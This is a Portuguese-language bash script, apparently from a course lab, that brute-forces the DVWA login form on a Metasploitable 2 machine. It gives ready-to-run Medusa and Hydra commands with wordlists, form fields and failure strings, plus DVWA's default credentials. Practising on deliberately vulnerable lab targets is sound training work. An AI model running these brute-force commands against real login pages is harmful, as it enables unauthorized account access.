#!/usr/bin/env bash
# =============================================================
# Cenário 2 — Força bruta no formulário de login do DVWA
# Alvo: DVWA embutido no Metasploitable 2 -> http://192.168.128.2/dvwa/
# Login padrão do DVWA: admin / password
# =============================================================
# Uso: ./03_dvwa_web.sh

ALVO="192.168.128.2"
USUARIOS="../wordlists/usuarios.txt"
SENHAS="../wordlists/senhas.txt"

# -------------------------------------------------------------
# Comando usado no desafio — Medusa, módulo http (conforme a aula)
# -------------------------------------------------------------
echo "[*] Medusa (módulo http)"
medusa -h "$ALVO" -U "$USUARIOS" -P "$SENHAS" -M http \
  -m PAGE:'/dvwa/login.php' \
  -m FORM:'username=^USER^&password=^PASS^&Login=Login' \
  -m 'FAIL=Login failed' -t 6

# -------------------------------------------------------------
# VARIAÇÕES — para isolar UMA única credencial (admin:password)
# de forma determinística, enviando o POST e analisando a resposta.
# -------------------------------------------------------------

# Opção A — Medusa, módulo web-form
echo
echo "[*] Variação A — Medusa (web-form)"
medusa -h "$ALVO" -U "$USUARIOS" -P "$SENHAS" -M web-form \
  -m FORM:"/dvwa/login.php" \
  -m FORM-DATA:"post?username=^USER^&password=^PASS^&Login=Login" \
  -m DENY-SIGNAL:"Login failed" -t 4

# Opção B — Hydra (http-form-post). A string após o último ":" é o
# sinal de FALHA (F=): o texto que aparece só quando o login dá errado.
echo
echo "[*] Variação B — Hydra (http-form-post)"
hydra "$ALVO" http-form-post \
  "/dvwa/login.php:username=^USER^&password=^PASS^&Login=Login:F=Login failed" \
  -l admin -P "$SENHAS" -t 4 -V
